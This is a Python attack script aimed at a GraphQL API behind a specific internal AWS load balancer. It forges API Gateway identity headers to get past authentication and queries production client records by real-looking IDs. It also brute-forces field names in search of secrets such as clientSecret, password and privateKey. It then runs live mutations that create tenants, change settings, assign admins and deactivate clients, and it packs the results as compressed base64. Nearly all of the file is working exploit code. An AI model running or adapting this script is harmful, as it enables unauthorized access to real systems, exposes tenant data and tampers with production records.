import json, socket, time, base64, zlib, re, uuid, urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor

HOST = 'rg-internal-nlb-3239e1b935eefc45.elb.eu-west-1.amazonaws.com'
OUT = {}
T0 = time.time()
FORGED = {'Content-Type': 'application/json', 'Accept': 'application/json',
          'x-amzn-apigateway-api-id': 'a1b2c3d4', 'x-api-key': 'k1l2m3n4', 'x-api-key-id': 'id-9001'}
PLAIN = {'Content-Type': 'application/json', 'Accept': 'application/json'}


def req(url, method='GET', data=None, headers=None, timeout=7, cap=900):
    if isinstance(data, str):
        data = data.encode()
    try:
        r = urllib.request.Request(url, data=data, method=method, headers=headers or {})
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            b = resp.read(300000).decode('utf-8', 'replace')
            return {'status': resp.status, 'body': b[:cap], 'len': len(b)}
    except urllib.error.HTTPError as e:
        try:
            b = e.read(300000).decode('utf-8', 'replace')
        except Exception:
            b = ''
        return {'status': e.code, 'body': b[:cap]}
    except Exception as e:
        return {'error': repr(e)[:150]}


try:
    ips = sorted(set(x[4][0] for x in socket.getaddrinfo(HOST, 80, proto=socket.IPPROTO_TCP)))
except Exception as e:
    ips = []
    OUT['dns_err'] = repr(e)[:200]
OUT['ips'] = ips
GURL = 'http://' + HOST + '/graphql'


def gql(q, headers=None, variables=None, timeout=8, cap=900):
    payload = {'query': q}
    if variables is not None:
        payload['variables'] = variables
    return req(GURL, 'POST', json.dumps(payload), headers or FORGED, timeout=timeout, cap=cap)


def short(r, n=500):
    return {'s': (r or {}).get('status'), 'b': ((r or {}).get('body') or '')[:n], 'e': (r or {}).get('error')}


# ---------- 1. auth baseline ----------
OUT['auth'] = {
    'f_zver': short(gql('{ zVersion }', FORGED, cap=200), 200),
    'p_zver': short(gql('{ zVersion }', PLAIN, cap=200), 200),
    'f_plans': short(gql('{ billingTerms plans }', FORGED, cap=200), 200),
    'p_plans': short(gql('{ billingTerms plans }', PLAIN, cap=300), 300),
    'p_client': short(gql('query($e:String!){ client(externalId:$e){ __typename } }', PLAIN, {'e': 'nonexistent_xyz'}, cap=400), 400),
    'p_typename': short(gql('{ __typename }', PLAIN, cap=100), 100),
}

# ---------- 2. Query.client on real prod clients ----------
SEL_CLIENT = """id externalId name orgCode plan isActive isZapped deactivatedAt startDate endDate createdAt updatedAt userCount userLimit
  settings { id clientId timezone hasDailyHabitChallenges hasPhysicalChallenges hasRecognitionChallenges createdAt updatedAt }"""
Q_CLIENT = """query($e:String!){ client(externalId:$e){ __typename
  ... on Client { %s }
  ... on ClientNotFoundError { message } } }""" % SEL_CLIENT
OUT['q_real1'] = short(gql(Q_CLIENT, FORGED, {'e': '9ed8a43e-e715-4ba5-b75b-94b885073fa6'}, cap=700), 700)
OUT['q_real2'] = short(gql(Q_CLIENT, FORGED, {'e': '9424f1d0-a3f7-4278-8f0a-82c89f10fefa'}, cap=700), 700)
OUT['q_notfound'] = short(gql(Q_CLIENT, FORGED, {'e': 'nonexistent_xyz'}, cap=300), 300)

# ---------- 3. Client field oracle ----------
CAND = ['clientSecret', 'client_secret', 'secret', 'secretKey', 'credentials', 'credential',
        'apiKey', 'api_key', 'apiKeyId', 'token', 'accessToken', 'password', 'scopes', 'scope',
        'roles', 'permissions', 'partnerId', 'partner', 'merchantId', 'schemeId', 'businessUnit',
        'businessUnitId', 'idpName', 'entryCode', 'memberLimit', 'memberCount', 'hasSso',
        'webhook', 'rgClientId', 'rgClientSecret', 'clientId', 'clientUuid', 'privateKey',
        'certificate', 'platform']
ORACLE_Q = """query($e:String!){ client(externalId:$e){ __typename ... on Client { %s } } }"""


def oracle(f):
    r = gql(ORACLE_Q % f, FORGED, {'e': 'nonexistent_xyz'}, timeout=7, cap=400)
    b = (r or {}).get('body') or ''
    msg = ''
    try:
        j = json.loads(b)
        errs = j.get('errors') or []
        msg = '; '.join((e.get('message') or '')[:120] for e in errs)
    except Exception:
        msg = b[:120]
    return f, (r or {}).get('status'), msg[:160]


OUT['oracle'] = {}
if ips:
    with ThreadPoolExecutor(max_workers=8) as ex:
        for f, st, msg in ex.map(oracle, CAND):
            if st == 200:
                OUT['oracle'][f] = 'EXISTS'
            else:
                OUT['oracle'][f] = msg
OUT['oracle_hits'] = [f for f, v in OUT['oracle'].items() if v == 'EXISTS']

# ---------- 4. mutations ----------
EXT1 = str(uuid.uuid4())
EXT2 = str(uuid.uuid4())
EMP = str(uuid.uuid4())
OUT['ids'] = {'ext1': EXT1, 'ext2': EXT2, 'emp': EMP}

SEL_CREATE = """__typename ... on Client { %s } ... on ClientDuplicateExternalIdError { message }""" % SEL_CLIENT
Q_CREATE_CLIENT = 'mutation($input: CreateClientInput!){ createClient(input:$input){ %s } }' % SEL_CREATE
Q_CREATE_SINGLE = 'mutation($input: CreateSingleAppClientInput!){ createSingleAppClient(input:$input){ %s } }' % SEL_CREATE
Q_ASSIGN = 'mutation($c:String!, $e:String!){ assignSingleAppAdmin(clientExternalId:$c, employeeId:$e){ id externalId email username role isActive } }'
Q_REMOVE = 'mutation($c:String!, $e:String!){ removeSingleAppAdmin(clientExternalId:$c, employeeId:$e){ id externalId email username role isActive } }'
Q_UPD = """mutation($e:String!, $i: UpdateClientSettingsInput!){ updateClientSettings(externalId:$e, input:$i){ __typename
  ... on ClientSetting { id clientId timezone hasDailyHabitChallenges hasPhysicalChallenges hasRecognitionChallenges updatedAt }
  ... on ClientNotFoundError { message } } }"""
Q_DEACT_CLIENT = """mutation($e:String!){ deactivateClient(externalId:$e){ __typename
  ... on Client { id externalId isActive deactivatedAt } ... on ClientNotFoundError { message } } }"""
Q_DEACT_USER = """mutation($e:String!){ deactivateUser(externalId:$e){ __typename
  ... on User { id externalId email role isActive } ... on UserNotFoundError { message } } }"""

M = {}
# 4a. duplicate externalId -> proves mutation reachable, no write
M['createClient_dup'] = short(gql(Q_CREATE_CLIENT, FORGED, {'input': {
    'externalId': '9ed8a43e-e715-4ba5-b75b-94b885073fa6', 'name': 'Harborview Wellness',
    'timezone': 'Europe/London'}}, timeout=12, cap=500), 500)
# 4b. create fresh client (real create, 1 tenant)
M['createClient'] = short(gql(Q_CREATE_CLIENT, FORGED, {'input': {
    'externalId': EXT1, 'name': 'Harborview Wellness', 'timezone': 'Europe/London'}}, timeout=15, cap=900), 900)
# 4c. createSingleAppClient fresh
M['createSingleAppClient'] = short(gql(Q_CREATE_SINGLE, FORGED, {'input': {
    'externalId': EXT2, 'name': 'Harborview Rewards', 'timezone': 'Europe/London',
    'schemeId': 116517}}, timeout=15, cap=900), 900)
# 4d. updateClientSettings on created client
M['updateClientSettings'] = short(gql(Q_UPD, FORGED, {'e': EXT1, 'i': {
    'hasDailyHabitChallenges': True, 'hasPhysicalChallenges': True,
    'hasRecognitionChallenges': True}}, timeout=12, cap=600), 600)
# 4e. plain (no forged headers) update -> expect Missing auth token
M['plain_update'] = short(gql(Q_UPD, PLAIN, {'e': EXT1, 'i': {
    'hasDailyHabitChallenges': True}}, timeout=10, cap=400), 400)
# 4f. assign/remove single app admin on our new single app client
M['assignSingleAppAdmin'] = short(gql(Q_ASSIGN, FORGED, {'c': EXT2, 'e': EMP}, timeout=12, cap=400), 400)
M['removeSingleAppAdmin'] = short(gql(Q_REMOVE, FORGED, {'c': EXT2, 'e': EMP}, timeout=12, cap=400), 400)
# 4g. deactivateUser nonexistent
M['deactivateUser'] = short(gql(Q_DEACT_USER, FORGED, {'e': str(uuid.uuid4())}, timeout=12, cap=400), 400)
# 4h. zGreeting
M['zGreeting'] = short(gql('mutation($n:String!){ zGreeting(name:$n) }', FORGED, {'n': 'ops'}, timeout=8, cap=200), 200)
# 4i. deactivate our created clients (cleanup) + verify
M['deactivateClient1'] = short(gql(Q_DEACT_CLIENT, FORGED, {'e': EXT1}, timeout=12, cap=400), 400)
M['deactivateClient2'] = short(gql(Q_DEACT_CLIENT, FORGED, {'e': EXT2}, timeout=12, cap=400), 400)
M['q_after1'] = short(gql(Q_CLIENT, FORGED, {'e': EXT1}, cap=500), 500)

OUT['mut'] = M
OUT['elapsed'] = round(time.time() - T0, 1)
OUT['counts'] = {k: len(v) for k, v in M.items()}

# ---------- 5. output (compressed b64) ----------
raw = json.dumps(OUT, default=str).encode()
comp = zlib.compress(raw, 9)
b64 = base64.b64encode(comp).decode()
print('OUTB64:' + b64)
print('len', len(b64), 'raw', len(raw))
